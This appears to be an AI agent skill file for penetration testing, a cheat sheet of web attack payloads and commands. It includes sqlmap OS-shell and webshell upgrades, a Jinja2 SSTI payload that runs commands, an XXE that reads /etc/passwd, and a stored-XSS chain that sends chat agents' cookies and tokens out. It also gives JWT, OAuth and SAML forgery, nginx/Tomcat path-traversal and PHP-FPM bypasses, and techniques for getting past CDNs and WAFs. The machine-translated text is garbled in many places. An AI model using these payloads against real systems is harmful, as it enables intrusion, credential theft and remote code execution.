---
name: web-attack-methods
description: >-
  WebFull-stack attack:SQLi/Command Injection/SSTI/XSS/SSRF/NoSQL,authenticationJWT/OAuth/SAML,LFI/Upload,Tomcat/WS/STOMP/XFF/PATH_INFO/CDN502/WangsuJSBypass challenge.Use when testing Web injection, auth bypass, server-side, WAF/CDN bypass.
metadata:
  tags: [Penetration testing, penetration-testing, red team]
---

## Web Attack technique (injection / authentication / Server-side / Miscellaneous / CDN)

```
=== Webinjection ===
SQLi: sqlmap -u URL --technique=BEUSTQ --risk=3 --level=5 --os-shell | Manual testing ' OR 1=1-- / ' AND SLEEP(5)--
  Bypass SEL/**/ECT,Case sensitivity,CHAR() | Upgrade OUTFILE→webshell / xp_cmdshell / UDF
Command Injection: ; | && $(cmd) `cmd` %0a | Space bypass$IFS,Bypasscatusetac/nl | OOB ;nslookup $(whoami).OOB
SSTI: {{7*7}}Jinja2 ${7*7}FreeMarker #{7*7}Ruby | Jinja2 {{config.__class__.__init__.__globals__['os'].popen('id').read()}}
XSS: HTML/attribute/JS/href/DOM/SVG | BypassCSPuseJSONP/AngularJS CDN | XXE: <!ENTITY xxe SYSTEM "file:///etc/passwd">/"http://OOB/"
🚨Stored XSS via WebSocket/STOMPChat: Customer Service System(OCS/LiveChat)ofagentPanel commoninnerHTML/v-htmlRendervisitorMessage(Vue domProps innerHTML)
  Attack chain: visitor STOMPconnection→Send containing<img src=x onerror=fetch(...)>the message→agentopen dialog→XSSatagentexecutes in browser→stealcookie/token/localStorage
  key: agentThe browser usually can reach the internet(Not affected by the backendair-gapRestrictions)! payloadTarget: document.cookie + localStorage + fetch(admin API).then(exfil)
  Bypass: mf:1(visitoridentity)the message, tp:0(Text Type)Content directlyinnerHTML; Image message usesurlfield(<img src>)Don’t walkinnerHTML
SSRF: BypassIP 2130706433/[::1]/nip.io/#@ | Cloud metadata169.254.169.254 | Redis gopher://127.0.0.1:6379/_
NoSQL: {"password":{"$ne":""}} / {"$regex":"^a"}

=== Authentication and Authorization ===
Authentication bypass: admin'-- | password reset(Predictabletoken/Hostheader injection) | MFABypass(Skip/brute force4-6bit) | X-Forwarded-ForRotationIP
IDOR: Swap resourcesIDHorizontal privilege escalation | Mass Assignment {"role":"admin","isAdmin":true}
JWT: jwt_tool -X a(alg none/RS256→HS256) | -CBrute-force weak keys | kidinjection | jku/x5uremote key
401/403Bypass: /admin/ /Admin /%2561dmin /admin;/ /admin..;/ | X-Original-URL/X-Rewrite-URL/X-Forwarded-For:127.0.0.1
OAuth/OIDC: redirect_uriManipulate(replace/Suffix/@obfuscation/Path Traversal) | stateMissing→CSRF | PKCEDowngrade | id_tokensetJWTAll attacks
SAML: XSWSignature Wrapping(SAML Raider) | Signature Stripping | Comment truncation admin<!---->@evil | Golden SAML(IdPprivate key)

=== Server-side ===
LFI: ../../../etc/passwd | php://filterRead source code | data:// expect:// phar:// | RCEchain:log poisoning/Session Poisoning/pharDeserialization
File Upload: shell.php.jpg/.PHP/.php./%00 | .htaccesschange parsing | GIF89a magic bytes | ImageMagick/Ghostscript
🚨Spring Boot ActuatorPath traversal bypassing authentication interceptors: Interceptor matching/api/*butactuatorWhitelist→/actuator/../api/v1/endpointBypass interceptors to reach protected endpoints
  Principle: Spring Security/Custom interceptor performs path matching before normalization,Tomcatroute after path normalization→Path traversal bypasses the interceptor but reaches the targetServlet
  verify: /actuator/healthreturn200(Whitelist)→/actuator/../targetPath also returned200(Bypass)vsDirect/targetreturn403/sign is empty(Blocked) | /actuator/health/../../target(Template path{*path}Path traversal)
  signverify weakness: many customsignValidation only checksheadernon-empty(sign:Arbitrary value+expTime:Any number passes)→Discoverycode:500rather than"sign is empty"=Verification passed | Quick check:sign:0orsign:aaafrom"sign is empty"Variable500=Check non-empty only
  Upgrade: Combined with bypassX-HTTP-Method-Override: POSTletGETRequest TriggerPOSTProcessor(SomeSpringConfiguration support)

=== WebMiscellaneous ===
🚨Tomcat ..;/ Bypassnginxpath restrictions: nginxno parsingURLin;(Treated as part of the path)butTomcatPut..;/treated as path traversal:
  /api/v1/v/..;/admin/path → nginxmatch/api/v1/v/(Allow) → TomcatResolves to/admin/path(Path traversal!)
  verify: Normal/adminreturnnginx 403, use/api/v1/v/..;/adminreturnTomcat 404 = Bypass successful
  Restrictions: Spring MVC DispatcherServletrouting independent of file system,Can only access samewarInternal static files/notMVCpath
  combination: CooperateSpring4ShellWrittenJSP webshell, or visitactuatorendpoint
🚨WebSocket/STOMPframe bypassnginxmethod restrictions: nginxtoPOST /api/v1/a/loginreturn405,butWebSocketAfter upgradeSTOMPFrame Not Restricted:
  1. GET /api/v1/v/ws/{3bit}/{8position randomized}/websocket → 101 Upgrade (WalkvisitorPath bypass)
  2. STOMP CONNECT → STOMP SEND destination:/app/a/login → direct accessSpringBackend
  SockJS XHRAlternative: POST .../xhr_sendSendSTOMPFrame(204=success), no real needWebSocket
  pit: CDNQuick disconnect("Another connection still open"), useraw socketcomparewebsocketLibraries are more stable
🚨X-Forwarded-ForBypass application layerIPBlacklist: CDNTrustXFFhead, Application fromXFFFetch Client-SideIPPerform blacklist check:
  Valid: X-Forwarded-For: 1.1.1.1 | X-Forwarded-For: 127.0.0.1, 10.0.0.1
  Invalid: X-Real-IP, X-Client-IP, CF-Connecting-IP, True-Client-IP, Forwarded
  detection: response contains {code:10010, msg:"Blacklist"} anddataThe field is your real oneIP
🚨PATH_INFO nginx deny bypass: nginx deny .phpFile(return146B nginx 404)butPHP-FPMviaPATH_INFOStill reachable:
  /denied/file.php → 404|146(nginxintercept) | /denied/file.php/ → 16B "File not found."(PHP-FPMExecute!)
  /denied/file.php/x → Same as above.PHP-FPMreturn"File not found."Explanation: the request passed throughnginx denyreachedPHP-FPM(It’s just that the script path is wrong)
  exploit: ifPHPConfigurationcgi.fix_pathinfo=1(default), /uploads/shell.jpg/x.php → PHPExecuteshell.jpg! | Find after confirming existenceFPMActualdocroot(may be related tonginxDifferent)
  Identify: nginx denyReturns fixed size(146Bstandard404), PHP-FPMreturn16B "File not found." → size difference indicates breakthrough signal
🚨Response size fingerprint(Hidden file discovery): CMS catch-allRoutes return a fixed-size homepage(as44004B), nginxreal404return146B
  File exists but is blockeddeny: return146B(nginx 404) | file does not exist: returncatch-allsize(44004B) | → 146B=File actually exists!
  Method: Batch scan paths,Classify by response size: catch-all=Does not exist, nginx404=Exists but disabled, Other sizes=reachable
WAFBypass decision tree: encoding→Protocol-level→path→Mutation→IPforge→smuggling | CORS: OriginReflection+Credentials:true
🚨CDN 502Bypass(URLpattern filtering): CDNtoadminPath return502hour,HTTPencoding/smuggling/All methods of transformation are ineffective→Protocol switching:
  ①WebSocketUpgrade: CDNUsually only filteredHTTPResponse,WSPath may not be in the filtering rules./api/v1/a/ws/return200and/api/v1/a/doLoginreturn502=WSPath is not filtered
  ②Find origin serverIPdirect connection: DNShistory/Certificate Transparency/SNIScan/same-subnet scan/Email headersReturn-Path/ShodanFingerprint Matching/CDNOrigin server configuration leak/Unique error page fingerprint→BypassCDNDirect connection to backend
  ③non-standard port: scanCDNNodes all ports,Certain ports may proxy different backends or have different filtering rules.(as8085exposeactuator)
  ④Path Traversal: /api/v1/v/..;/a/doLoginletTomcatroute toadminbutCDNMight not be recognized(Note:CDNStill may filter the response)
  ⑤Wildcard DNS detection: All subdomains resolve toCDN=WildcardDNS,are not real records. Use114.114.114.114/8.8.8.8Comparison results
🚨WSCN/WangsuCDN JSChallenge identification and bypass: response contains`_jsc_ch_conf`+`ws_sec_page.js`=WangsuJSChallenge(notWAFintercept)
  feature: cv:".Domain",mt:"jhsq987",chType/chTs/chID/chHashfield | 403Page6000+ByteContain"Embed Iframe"
  Bypass: CDNOnly SpecificpathWhitelist(as/c/)Skip the challenge→useSpring Boot ..;/ traversal(`/c/..;/target_path`)tunnel to other backend routes
  Identify backend framework: JSONError`{"timestamp":...,"status":...,"error":...,"path":...}`=Spring Boot | 405=The route exists but the method is wrong

=== CDNBypass(target hidden inCDNAfter,adminInterface was502) ===
CDN 502analysis: DistinguishURLpattern filtering(Fixed timing~0.3s,All Methods/encoding/port/All nodes502)vsResponse content filteringvsBackend is down
  key judgment: Path Traversal(`/api/v1/v/..;/a/doLogin`)If returnedTomcat 404=PivotingCDNto backend,return502=CDN URLPattern Interception
  nginx 502 vs CDN PWS 502: nginx=Edge reverse proxy is down, PWS=CDNGlobal Policy
```
